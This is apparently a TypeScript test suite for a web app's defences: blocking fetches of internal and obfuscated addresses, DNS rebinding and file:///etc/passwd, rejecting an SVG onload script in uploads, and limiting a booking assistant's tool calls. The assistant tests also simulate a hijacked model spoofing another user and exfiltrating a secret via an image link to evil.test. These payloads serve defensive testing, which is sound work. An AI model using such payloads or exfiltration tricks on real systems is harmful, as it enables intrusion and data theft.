import assert from 'node:assert/strict';
import { createServer } from 'node:http';
import type { AddressInfo } from 'node:net';
import { after, test } from 'node:test';
import { z } from 'zod';
import { plainText, runAssistant, type Model, type Tool, type Turn } from '../src/ai/assistant.ts';
import { isPublicAddress, safeFetch } from '../src/security/safe-fetch.ts';
import { acceptImage } from '../src/security/upload.ts';

// Fetching an address a user typed

let hits = 0;
const inner = createServer((_, res) => { hits++; res.end('internal secrets'); });
await new Promise<void>((r) => inner.listen(0, '127.0.0.1', r));
after(() => { inner.closeAllConnections(); inner.close(); });
const port = (inner.address() as AddressInfo).port;
const answers = (...ips: string[]) => ((_: string, o: any, cb: any) => cb(null, ips.map((address) => ({ address, family: address.includes(':') ? 6 : 4 })))) as any;

test('inside addresses are recognised, in every spelling', () => {
  for (const ip of ['127.0.0.1', '10.1.2.3', '172.16.0.1', '192.168.1.1', '169.254.169.254', '100.64.0.1', '0.0.0.0', '224.0.0.1', '255.255.255.255',
    '::1', '::', 'fe80::1', 'fc00::1', 'fd00:ec2::254', '::ffff:127.0.0.1', '::ffff:7f00:1', '64:ff9b::7f00:1', '2002:7f00:1::', '2001:db8::1', 'ff02::1', 'nonsense']) {
    assert.equal(isPublicAddress(ip), false, ip);
  }
  for (const ip of ['8.8.8.8', '1.1.1.1', '172.32.0.1', '2606:4700:4700::1111']) assert.equal(isPublicAddress(ip), true, ip);
});

test('our own network can’t be reached through a typed address', async () => {
  const go = (url: string, lookup?: any) => safeFetch(url, { allowHttp: true, lookup });
  for (const url of [`http://127.0.0.1:${port}/`, `http://0x7f.1:${port}/`, `http://2130706433:${port}/`, `http://[::1]:${port}/`, `http://[::ffff:127.0.0.1]:${port}/`]) {
    await assert.rejects(go(url), /not public/, url);
  }
  await assert.rejects(go(`http://localhost:${port}/`), /not public/);
  await assert.rejects(go(`http://innocent.test:${port}/`, answers('127.0.0.1')), /not public/, 'a name that points inside');
  await assert.rejects(go(`http://innocent.test:${port}/`, answers('8.8.8.8', '127.0.0.1')), /not public/, 'one bad answer is enough');
  await assert.rejects(go('file:///etc/passwd'), /https/);
  await assert.rejects(go('http://user:pass@example.com/'), /passwords/);
  await assert.rejects(safeFetch('http://example.com/'), /https/);
  assert.equal(hits, 0);
});

test('the address that was checked is the one that is used', async () => {
  // First answer is public (a retired range nobody uses), the next points inside. Only one question may be asked.
  let asked = 0;
  const flipping = (_: string, o: any, cb: any) => cb(null, [{ address: asked++ ? '127.0.0.1' : '192.88.99.1', family: 4 }]);
  await assert.rejects(safeFetch(`http://flip.test:${port}/`, { allowHttp: true, lookup: flipping as any, timeoutMs: 300 }));
  assert.equal(asked, 1);
  assert.equal(hits, 0);
});

// Uploads

test('pictures are judged by their bytes, renamed, and served harmlessly', () => {
  const png = Buffer.concat([Buffer.from('89504e470d0a1a0a', 'hex'), Buffer.alloc(20)]);
  const ok = acceptImage(png);
  assert.match(ok.key, /^[0-9a-f-]{36}\.png$/);
  assert.equal(ok.headers['x-content-type-options'], 'nosniff');
  for (const bad of ['<svg onload="alert(1)">', '<html><script>', 'GIF89a', '', 'RIFF1234WAVE']) {
    assert.throws(() => acceptImage(Buffer.from(bad)), /PNG, JPEG or WebP/, bad);
  }
  assert.throws(() => acceptImage(png, 10), /under 5 MB/);
});

// The assistant. The "model" here is a script that has been taken over by a hostile message.

type Ctx = { userId: string };
const ran: [string, Ctx, unknown][] = [];
const tools: Record<string, Tool<Ctx>> = {
  my_bookings: { description: 'Lists bookings', effect: 'read', input: z.strictObject({ limit: z.number().max(10).optional() }),
    run: async (ctx, args) => { ran.push(['my_bookings', ctx, args]); return [{ owner: ctx.userId }]; } },
  cancel_booking: { description: 'Cancels', effect: 'change', input: z.strictObject({ id: z.uuid() }),
    run: async (ctx, args) => { ran.push(['cancel_booking', ctx, args]); } },
};
const script = (...turns: Partial<Turn>[]): Model & { heard: string[] } => {
  const heard: string[] = [];
  return Object.assign(async (messages: any[]) => {
    heard.push(...messages.filter((m) => m.role === 'tool').map((m) => m.content));
    return { text: '', calls: [], tokens: 10, ...(turns.shift() ?? { text: 'done' }) };
  }, { heard });
};
const call = (name: string, args: unknown) => ({ id: 'c', name, args });
const ask = (model: Model, extra = {}) => { ran.length = 0; return runAssistant({ model, tools, ctx: { userId: 'me' }, message: 'hi', ...extra }); };

test('the assistant acts only as the signed-in person', async () => {
  const model = script({ calls: [call('my_bookings', {}), call('my_bookings', { userId: 'someone-else' })] });
  await ask(model);
  assert.deepEqual(ran, [['my_bookings', { userId: 'me' }, {}]]);
  assert.ok(model.heard.includes('Refused: bad arguments'));
});

test('it can propose a change but never make one', async () => {
  const id = '7b0c5a2e-8d5f-4a53-9b1e-2f6d1c3a4b5c';
  const r = await ask(script({ calls: [call('cancel_booking', { id })] }));
  assert.deepEqual(ran, []);
  assert.deepEqual(r.proposals, [{ tool: 'cancel_booking', args: { id } }]);
});

test('made-up tools are refused, including names every object has', async () => {
  const model = script({ calls: [call('delete_everything', {}), call('constructor', {}), call('__proto__', {})] });
  await ask(model);
  assert.deepEqual(model.heard, Array(3).fill('Refused: no such tool'));
});

test('it can’t run for ever, or do a hundred things at once', async () => {
  let turns = 0;
  const loop: Model = async () => (turns++, { text: '', calls: [call('my_bookings', {})], tokens: 10 });
  assert.equal((await ask(loop)).stopped, 'steps');
  assert.equal(turns, 6);
  const greedy: Model = async () => ({ text: '', calls: [call('my_bookings', {})], tokens: 15_000 });
  assert.equal((await ask(greedy)).stopped, 'tokens');
  assert.equal(ran.length, 1);
  await ask(script({ calls: Array.from({ length: 100 }, () => call('my_bookings', {})) }));
  assert.equal(ran.length, 4);
});

test('its text can’t smuggle data out through a picture or a link', () => {
  const out = plainText(
    'Hi ![x](https://evil.test/?q=secret) ![y][ref] [click](https://evil.test/a) [ours](https://studio.test/b) https://evil.test/c javascript://x https://studio.test/d',
    ['studio.test'],
  );
  assert.doesNotMatch(out, /evil|secret|javascript:/);
  assert.match(out, /ours \(https:\/\/studio\.test\/b\)/);
  assert.match(out, /https:\/\/studio\.test\/d/);
});
